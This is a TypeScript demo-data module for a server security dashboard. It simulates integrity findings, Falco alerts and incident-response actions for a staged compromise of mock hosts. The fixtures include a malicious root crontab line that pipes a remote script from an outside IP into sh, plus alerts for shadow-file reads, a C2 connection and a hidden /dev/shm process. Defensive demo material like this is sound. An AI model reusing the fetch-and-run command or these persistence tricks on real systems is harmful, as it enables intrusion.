import { recordDemoAudit } from './demo-audit'
import type { FalcoEvent, IntegrityFinding, IntegrityMinion, integrity } from './server'
import { atLeast, type FalcoPriority } from '../lib/integrity'
import { INTEGRITY_ACTION_MARKER, QUARANTINE_DIR } from '../lib/integrity-actions'

/*
 * The demo's integrity check and Falco alerts, kept in the browser. The story: someone got into
 * db-01 (a setuid shell in /tmp, a root login from abroad, Falco catching writes to /usr/bin), and
 * web-02 grew an account with its own SSH key and a port nobody asked for.
 */

const delay = <T>(v: T) => new Promise<T>((r) => setTimeout(() => r(v), 100))
const now = Date.now()
const ago = (h: number) => new Date(now - h * 3600_000).toISOString()

let nextId = 1
const item = (minion: string, check: string, it: string, detail: string, firstSeenH: number, goneH: number | null = null): IntegrityFinding => ({
  id: nextId++,
  minion,
  check,
  item: it,
  detail,
  state: 'new',
  firstSeen: ago(firstSeenH),
  lastSeen: ago(goneH ?? 1),
  goneAt: goneH === null ? null : ago(goneH),
  acceptedBy: null,
  acceptedAt: null,
})

let findings: IntegrityFinding[] = [
  item('db-01', 'suid-tmp', '/tmp/.cache/bash', 'owned by root', 13),
  item('db-01', 'tmp-process', '/dev/shm/.k/kworkerds', 'kworkerds (pid 30411)', 13, 7),
  item('db-01', 'cron', '/var/spool/cron/crontabs/root: curl -fsSL http://185.220.101.7/u.sh | sh', '*/10 * * * *', 13),
  item('db-01', 'logins', 'root from 185.220.101.7', 'last 2026-12-12 21:14:09 UTC', 13),
  item('web-02', 'accounts', 'tmpadmin', 'uid 1001, /bin/bash', 31),
  item('web-02', 'ssh-keys', 'tmpadmin ssh-rsa …P9sW2xQe7uJ0aB5n', '/home/tmpadmin/.ssh/authorized_keys', 31),
  item('web-02', 'ports', 'tcp/8000 python3', '0.0.0.0 /usr/bin/python3', 31),
]

/** what every demo minion had at its first check */
const BASELINE: Array<[string, string, string]> = [
  ['accounts', 'root', 'uid 0, /bin/bash'],
  ['accounts', 'deploy', 'uid 1000, /bin/bash'],
  ['ssh-keys', 'deploy ssh-ed25519 …pXw7RkT0mYc1Z', '/home/deploy/.ssh/authorized_keys'],
  ['sudoers', '%sudo ALL=(ALL:ALL) ALL', '/etc/sudoers'],
  ['sudoers', 'deploy ALL=(root) NOPASSWD: /usr/bin/systemctl', '/etc/sudoers.d/deploy'],
  ['cron', '/etc/crontab: cd / && run-parts --report /etc/cron.hourly', '17 * * * *'],
  ['services', 'cron.service', '/usr/lib/systemd/system/cron.service'],
  ['services', 'ssh.service', '/usr/lib/systemd/system/ssh.service'],
  ['services', 'salt-minion.service', '/usr/lib/systemd/system/salt-minion.service'],
  ['services', 'systemd-journald.service', '/usr/lib/systemd/system/systemd-journald.service'],
  ['ports', 'tcp/22 sshd', '0.0.0.0 /usr/sbin/sshd'],
  ['logins', 'deploy from 10.0.9.4', 'last 2026-12-01 08:02:44 UTC'],
]
const baseline: Record<string, number> = { 'web-01': BASELINE.length, 'web-02': BASELINE.length, 'db-01': BASELINE.length, 'mon-01': BASELINE.length }
let accepted: Record<string, number> = { 'web-01': 1 }
const checked: Record<string, { checkedAt: string; baselineAt: string | null; error: string | null }> = {
  'web-01': { checkedAt: ago(1), baselineAt: ago(24 * 20), error: null },
  'web-02': { checkedAt: ago(1), baselineAt: ago(24 * 20), error: null },
  'db-01': { checkedAt: ago(1), baselineAt: ago(24 * 20), error: null },
  'mon-01': { checkedAt: ago(1), baselineAt: ago(24 * 20), error: null },
  'worker-01': { checkedAt: ago(1), baselineAt: null, error: 'osquery is not installed' },
}

let falcoSetUp = true
let token = 'fal_demo1Wq7xK2pR9vN4sT6yB3mJ8hL0cF5dG'
const falcoUrl = () => `${window.location.origin}/api/ingest/falco/${token}`

let eventId = 1
const event = (minion: string, rule: string, priority: FalcoPriority, output: string, h: number, fields: Record<string, string> = {}): FalcoEvent => ({
  id: eventId++,
  at: ago(h),
  receivedAt: ago(h),
  minion,
  hostname: minion,
  rule,
  priority,
  output,
  fields: JSON.stringify(fields),
  tags: JSON.stringify(['host', 'filesystem']),
  source: 'syscall',
})

const events: FalcoEvent[] = [
  event('web-01', 'Terminal shell in container', 'notice', 'A shell was spawned in a container with an attached terminal (user=root shell=sh container_name=app parent=runc)', 30, { 'proc.name': 'sh', 'container.name': 'app' }),
  event('web-02', 'Read sensitive file untrusted', 'warning', 'Sensitive file opened for reading by non-trusted program (file=/etc/shadow proc=python3 user=tmpadmin)', 28, { 'fd.name': '/etc/shadow', 'proc.name': 'python3' }),
  event('db-01', 'Read sensitive file untrusted', 'warning', 'Sensitive file opened for reading by non-trusted program (file=/etc/shadow proc=bash user=postgres)', 13.2, { 'fd.name': '/etc/shadow', 'proc.name': 'bash' }),
  event('db-01', 'Write below binary dir', 'error', 'File below a known binary directory opened for writing (file=/usr/bin/ps proc=bash user=root)', 13, { 'fd.name': '/usr/bin/ps', 'proc.name': 'bash' }),
  event('db-01', 'Execution from /dev/shm', 'warning', 'File execution detected from /dev/shm (proc=/dev/shm/.k/kworkerds user=root)', 12.9, { 'proc.exepath': '/dev/shm/.k/kworkerds' }),
  event('db-01', 'Outbound Connection to C2 Servers', 'critical', 'Outbound connection to C2 server (connection=10.0.2.21:51122->185.220.101.7:443 proc=kworkerds)', 12.8, { 'fd.sip': '185.220.101.7', 'proc.name': 'kworkerds' }),
  event('mon-01', 'Redirect STDOUT/STDIN to Network Connection in Container', 'notice', 'Redirect stdout/stdin to network connection (proc=nc container_name=debug)', 4, { 'proc.name': 'nc' }),
].reverse()

const minionRow = (minion: string): IntegrityMinion => ({
  minion,
  checkedAt: checked[minion].checkedAt,
  jid: '20261213060000123456',
  error: checked[minion].error,
  baselineAt: checked[minion].baselineAt,
  baseline: baseline[minion] ?? 0,
  accepted: accepted[minion] ?? 0,
  findings: findings.filter((f) => f.minion === minion).length,
})

export const demoIntegrity: typeof integrity = {
  overview: (minion?: string) => {
    const want = (id: string) => !minion || id === minion
    const day = events.filter((e) => want(e.minion) && Date.parse(e.receivedAt) > Date.now() - 86_400_000)
    return delay({
      findings: findings.filter((f) => want(f.minion)).map((f) => ({ ...f })),
      minions: Object.keys(checked).filter(want).sort().map(minionRow),
      schedules: [{ id: 99, name: 'Integrity check', target: '*', targetType: 'glob', cron: '0 */6 * * *', enabled: true, lastRunAt: ago(1) }],
      falco: {
        setUp: falcoSetUp,
        lastAt: events.find((e) => want(e.minion))?.receivedAt ?? null,
        day: day.length,
        urgent: day.filter((e) => atLeast(e.priority, 'critical')).length,
        minions: new Set(day.map((e) => e.minion)).size,
        keep: 'notice',
        notify: 'warning',
      },
    })
  },
  items: (minion: string) => {
    const base = BASELINE.slice(0, baseline[minion] ?? 0).map(([check, it, detail]): IntegrityFinding => ({ ...item(minion, check, it, detail, 24 * 20), state: 'baseline' }))
    return delay({ items: [...findings.filter((f) => f.minion === minion), ...base] })
  },
  accept: (sel: { ids?: number[]; minion?: string }) => {
    const hit = findings.filter((f) => (sel.ids ? sel.ids.includes(f.id) : f.minion === sel.minion))
    findings = findings.filter((f) => !hit.includes(f))
    accepted = { ...accepted }
    for (const f of hit) if (!f.goneAt) accepted[f.minion] = (accepted[f.minion] ?? 0) + 1
    if (hit.length) recordDemoAudit({ username: 'demo', client: 'admin', fun: 'integrity.accept', target: [...new Set(hit.map((f) => f.minion))].join(','), args: JSON.stringify({ findings: hit.map((f) => `${f.check}: ${f.item}`) }), outcome: 'ok' })
    return delay({ accepted: hit.length })
  },
  reset: (minion: string) => {
    findings = findings.filter((f) => f.minion !== minion)
    baseline[minion] = 0
    accepted = { ...accepted, [minion]: 0 }
    if (checked[minion]) checked[minion] = { ...checked[minion], baselineAt: null }
    recordDemoAudit({ username: 'demo', client: 'admin', fun: 'integrity.reset', target: minion, outcome: 'ok' })
    return delay({ ok: true as const })
  },
  falcoEvents: (q = {}) => {
    const min = q.priority
    const list = events.filter((e) => (!q.minion || e.minion === q.minion) && (!min || atLeast(e.priority, min)) && (!q.before || e.id < q.before))
    const limit = q.limit ?? 100
    return delay({ events: list.slice(0, limit), more: list.length > limit })
  },
  falcoSetup: () => {
    falcoSetUp = true
    return delay({ url: falcoUrl(), keep: 'notice' as const, notify: 'warning' as const })
  },
  rotateFalcoToken: () => {
    token = `fal_demo${Math.random().toString(36).slice(2, 14)}`
    recordDemoAudit({ username: 'demo', client: 'admin', fun: 'falco.rotate_token', target: 'falco', outcome: 'ok' })
    return delay({ url: falcoUrl() })
  },
}

/** What an action script (lib/integrity-actions) prints on a demo minion: its success line. */
export function demoIntegrityAction(cmd: string): string {
  const id = cmd.match(new RegExp(`${INTEGRITY_ACTION_MARKER} (\\S+)`))?.[1]
  const v = (name: string) => cmd.match(new RegExp(`^${name}='([^']*)'`, 'm'))?.[1] ?? ''
  const q = `${QUARANTINE_DIR}/${new Date().toISOString().replace(/[-:]|\.\d+/g, '').slice(0, 15)}Z-4242`
  switch (id) {
    case 'kill':
      return `killed 1 process(es) running ${v('P')}`
    case 'quarantine':
      return `moved ${v('F')} to ${q}${v('F')}`
    case 'lock':
      return `locked ${v('U')}: password off, account expired, shell /usr/sbin/nologin, its processes killed`
    case 'remove-key':
      return `removed the key ending ${v('K')} from ${v('F')} (the old file is in ${q}${v('F')})`
    case 'disable-cron':
      return `commented out the job in ${v('F')} (the old file is in ${q}${v('F')})`
    case 'stop-service':
      return `stopped and disabled ${v('S')}`
    case 'kill-listener':
      return `killed what listened on ${v('PROTO')}/${v('PORT')}: python3(18422)`
    case 'block':
      return `dropping everything from ${v('A')} (until reboot, or Lift blocks)`
    case 'unblock':
      return 'address blocks lifted'
    case 'isolate':
      return 'isolated: only the master (10.0.0.2) gets through, until reboot or Lift isolation'
    case 'unisolate':
      return 'isolation lifted'
    default:
      return `FAILED: unknown action ${id}`
  }
}
